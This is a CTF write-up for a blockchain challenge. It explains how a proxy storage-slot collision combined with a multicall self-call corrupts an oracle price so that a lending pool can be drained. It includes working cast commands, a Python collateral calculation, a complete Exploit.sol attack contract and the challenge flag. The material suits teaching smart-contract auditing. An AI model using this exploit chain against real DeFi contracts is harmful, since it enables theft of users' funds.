# The Timekeeper's Paradox

**Category:** Blockchain · **Points:** 500 · **Solves at capture:** 0 · **Flag:** `COMPFEST18{t1m3k33p3r_pr1c3_0r4cl3_m4n1p_v14_st0r4g3_c0ll1s10n_le4k3dddddd_n0000000}`

---

## Challenge Description

> The Timekeeper Protocol governs a DeFi ecosystem — a governance token, a price oracle, an upgradeable proxy, and a lending pool. The lending pool holds 50 ETH. You've been given a small allocation of governance tokens. Can you find the paradox in time?

We're handed a five-contract DeFi system and a simple win condition: drain every last wei of ETH from the lending pool. We start with 10,000 TKG governance tokens. The pool holds 50 ETH and is backed by an oracle-driven collateral system. The governance contract has a 7-day timelock and a 51% quorum we can never reach with only 1% of the token supply.

Sounds locked down. It is not.

---

## Initial Analysis

The five contracts and their roles:

| Contract | Role |
|---|---|
| `TimekeeperToken` | ERC-20 governance token (TKG, 18 decimals) |
| `TimekeeperOracle` | Stores and reports the TKG/ETH exchange rate |
| `TimekeeperProxy` | Upgradeable proxy that wraps the oracle via `delegatecall` |
| `TimekeeperLending` | Deposit/borrow pool; queries the proxy for price |
| `TimekeeperGovernance` | On-chain voting + 7-day timelock for admin actions |

`Setup.sol` confirms the initial state:
- Oracle initialized at `1000 * 1e18` (1000 TKG per ETH — the "normal" price)
- Lending pool funded with 50 ETH
- Player receives 10,000 TKG via an unrestricted `mint()` call

The win condition is blunt:

```solidity
function isSolved() external view returns (bool) {
    return address(lending).balance == 0;
}
```

The governance path is a dead end by design — we hold 1% of supply and quorum is 51%. The interesting attack surface is the proxy and how the lending pool reads prices from it.

---

## The Vulnerability / Core Concept

There are two bugs. Each one alone is useful; chained together they drain the pool in four transactions.

### Bug 1: Proxy Storage Collision

To understand this, we need to understand `delegatecall`. A normal contract call runs another contract's code in *that contract's* storage context. A `delegatecall` runs another contract's code in *the caller's* storage context. This is how upgradeable proxies work: the proxy holds state, the implementation holds logic.

`TimekeeperProxy` uses `delegatecall` in its fallback to forward calls to the oracle:

```solidity
let result := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
```

When the lending pool calls `getLatestPrice()` on the proxy address, the oracle's code executes — but it reads the *proxy's* storage. That's the intended design. The problem is that the proxy and oracle were laid out independently, and their sequential storage slots do not agree on what lives where.

**Proxy storage layout:**
```
slot 0: admin
slot 1: implementation
slot 2: pendingAdmin        ← admin change mechanism
```

**Oracle storage layout:**
```
slot 0: admin
slot 1: reporter
slot 2: latestPrice         ← the exchange rate
```

When `getLatestPrice()` executes inside a delegatecall from the proxy, `latestPrice` refers to storage slot 2 in the *proxy*. That slot holds `pendingAdmin`.

```solidity
// TimekeeperOracle.sol
function getLatestPrice() external view returns (uint256) {
    return latestPrice;  // reads proxy's slot 2 = pendingAdmin
}
```

So the effective oracle price returned to the lending pool is `uint256(uint160(proxy.pendingAdmin))`. If we can set `pendingAdmin` to `address(1)`, the oracle reports a price of `1`.

### Bug 2: `multicall` Self-Call Escalates `msg.sender`

Changing `pendingAdmin` looks impossible at first glance:

```solidity
function setPendingAdmin(address _pendingAdmin) external {
    require(msg.sender == address(this), "Only self");
    pendingAdmin = _pendingAdmin;
}
```

An externally owned account (EOA) can't normally make `msg.sender` equal to the proxy's own address. But the proxy also exposes this:

```solidity
function multicall(bytes[] calldata data) external returns (bytes[] memory results) {
    results = new bytes[](data.length);
    for (uint256 i = 0; i < data.length; i++) {
        (bool success, bytes memory result) = address(this).call(data[i]);
        require(success, "Multicall: call failed");
        results[i] = result;
    }
}
```

The critical line is `address(this).call(data[i])`. When our wallet calls `multicall`, our wallet is the outer `msg.sender`. But `multicall` then makes a new external call *from the proxy* back to itself. Inside that nested call, `msg.sender` is the proxy's own address. The `"Only self"` check passes.

### Why the Governance System Doesn't Help

The governance contract is real and well-constructed. Voting, quorum, timelock — all functional. But it protects the *governance-controlled* upgrade and reporter paths. We never touch those. We walk straight through `multicall`, a public function with no governance involvement, and overwrite the storage slot the oracle misreads as a price. Strong access control in one layer is irrelevant when a different public function reaches the same sensitive state.

### The Math: Why `price = 1` Drains Everything

The lending pool uses this formula when we try to borrow ETH against TKG collateral:

```solidity
collateralValueInETH = (pos.tokenCollateral * 1e18) / price;
maxBorrow = (collateralValueInETH * RATIO_PRECISION) / COLLATERAL_RATIO;
// = (collateralValueInETH * 100) / 150
```

At the intended price of `1000 * 1e18`, borrowing 50 ETH would require an enormous TKG deposit. At `price = 1`:

```
collateralValueInETH = (tokenCollateral * 1e18) / 1
maxBorrow = (tokenCollateral * 1e18 * 100) / 150
```

To borrow 50 ETH (`50e18` wei), we need:

```
tokenCollateral >= ceil(50e18 * 150 / (100 * 1e18)) = 75
```

That's **75 base units of TKG** — since TKG has 18 decimal places, this is `0.000000000000000075 TKG`. We hold 10,000 whole TKG. We have this covered by about 13 orders of magnitude.

---

## Exploitation

The full attack is four steps. `solve.sh` handles all of them automatically.

### Step 1: Corrupt the Oracle Price via `multicall`

We encode a call to `setPendingAdmin(address(1))` and pass it inside `multicall`. The proxy calls itself, `msg.sender` becomes the proxy's address, the `"Only self"` check passes, and storage slot 2 is written with `1`.

```bash
INNER=$(cast calldata 'setPendingAdmin(address)' \
    0x0000000000000000000000000000000000000001)

cast send "$PROXY" 'multicall(bytes[])' "[$INNER]" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"
```

After this, any call to `getLatestPrice()` routed through the proxy returns `1`. We deliberately do *not* call `acceptAdmin()` — that function zero-clears `pendingAdmin`, which would reset the price to 0 and break the borrow check.

### Step 2: Deposit the Minimum Collateral

`solve.sh` computes the required collateral dynamically from the live pool balance, using ceiling division to avoid off-by-one errors:

```python
# embedded in solve.sh
b = int(sys.argv[1])          # pool balance in wei
d = 100 * 10**18
collateral = (b * 150 + d - 1) // d   # = 75 for a 50 ETH pool
```

Then:

```bash
cast send "$TOKEN" 'approve(address,uint256)' "$LENDING" "$COLLATERAL" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"

cast send "$LENDING" 'depositToken(uint256)' "$COLLATERAL" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"
```

### Step 3: Borrow All 50 ETH

```bash
cast send "$LENDING" 'borrowETH(uint256)' "$POOL_BALANCE" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"
```

The lending pool asks the proxy for the price, gets `1`, runs the collateral math, determines we have more than enough, and sends us 50 ETH.

### Exploit.sol — One-Transaction Version

`Exploit.sol` packages the same four steps into a single `attack()` call. It also uses the unrestricted `mint()` on `TimekeeperToken` (no access control at all on that function) to self-issue the 75 collateral units rather than spending tokens we already own:

```solidity
function attack() external {
    // Corrupt storage slot 2 via multicall self-call
    bytes[] memory calls = new bytes[](1);
    calls[0] = abi.encodeCall(ITimekeeperProxy.setPendingAdmin, (address(1)));
    proxy.multicall(calls);

    require(lending.getOraclePrice() == 1, "price corruption failed");

    uint256 poolBalance = address(lending).balance;
    uint256 divisor = 100 * 1e18;
    uint256 collateral = (poolBalance * 150 + divisor - 1) / divisor;

    token.mint(address(this), collateral);          // unrestricted mint
    token.approve(address(lending), collateral);
    lending.depositToken(collateral);
    lending.borrowETH(poolBalance);

    (bool ok, ) = payable(msg.sender).call{value: address(this).balance}("");
    require(ok, "ETH forwarding failed");
}
```

---

## Key Commands / Payloads

```bash
# Full solve — discovers all addresses from Setup, no hardcoding needed
./solve.sh '<RPC_URL>' '<PRIVATE_KEY>' '<SETUP_ADDRESS>'

# Manually encode the multicall payload
cast calldata 'setPendingAdmin(address)' 0x0000000000000000000000000000000000000001

# Verify oracle corruption before proceeding
cast call "$LENDING" 'getOraclePrice()(uint256)' --rpc-url "$RPC_URL"
# Expected: 1

# Check win condition
cast call "$SETUP" 'isSolved()(bool)' --rpc-url "$RPC_URL"
# Expected: true
```

---

## Flag

```
COMPFEST18{t1m3k33p3r_pr1c3_0r4cl3_m4n1p_v14_st0r4g3_c0ll1s10n_le4k3dddddd_n0000000}
```

Terminal output after running `solve.sh`:

```
[*] token:   0x...
[*] proxy:   0x...
[*] lending: 0x...
[+] delegated oracle price: 1
[*] pool balance: 50000000000000000000 wei
[*] required collateral: 75 base units of TKG
[+] isSolved: true
```

---

## Key Takeaways

**The core bug is a proxy storage layout collision.** The proxy and oracle were designed independently, each assigning state variables to sequential slots. When the oracle runs inside a `delegatecall` from the proxy, it reads the proxy's storage — and slot 2 means something completely different in each contract (`pendingAdmin` vs `latestPrice`). The correct fix is to use a collision-resistant storage slot for sensitive proxy variables, like EIP-1967's `keccak256("eip1967.proxy.implementation") - 1` pattern. Ironically, `TimekeeperProxy` *does* use an EIP-1967 slot for `implementation` in its assembly blocks, but `pendingAdmin` was left in a naive sequential slot.

**`multicall` with `address(this).call(...)` changes `msg.sender`.** Any contract that both exposes a `multicall` and has functions gated on `msg.sender == address(this)` is vulnerable to this pattern. The self-call inside `multicall` is an external call, which means the EVM sets `msg.sender` to the calling contract. This is a well-documented footgun — OpenZeppelin's `Multicall` uses `delegatecall` specifically to avoid this, though that introduces its own considerations.

**Never expose an unrestricted `mint()`.** `TimekeeperToken.mint()` has no access control whatsoever. Anyone can mint arbitrary TKG. This wasn't even necessary for the primary exploit, but it's a critical vulnerability in its own right.

**Layered security only works if every path to the sensitive state goes through the layers.** The governance system here is legitimate — quorum, timelock, proposal lifecycle. But it only guards the *governance-controlled* upgrade path. The `multicall` path bypasses governance entirely. When auditing access control, follow every path to a sensitive write, not just the obvious one.

**Relevant reading:**
- [EIP-1967: Standard Proxy Storage Slots](https://eips.ethereum.org/EIPS/eip-1967)
- [OpenZeppelin: Writing Upgradeable Contracts](https://docs.openzeppelin.com/upgrades-plugins/1.x/writing-upgradeable)
- [Trail of Bits: Contract Upgrade Anti-patterns](https://blog.trailofbits.com/2018/09/05/contract-upgrade-anti-patterns/)
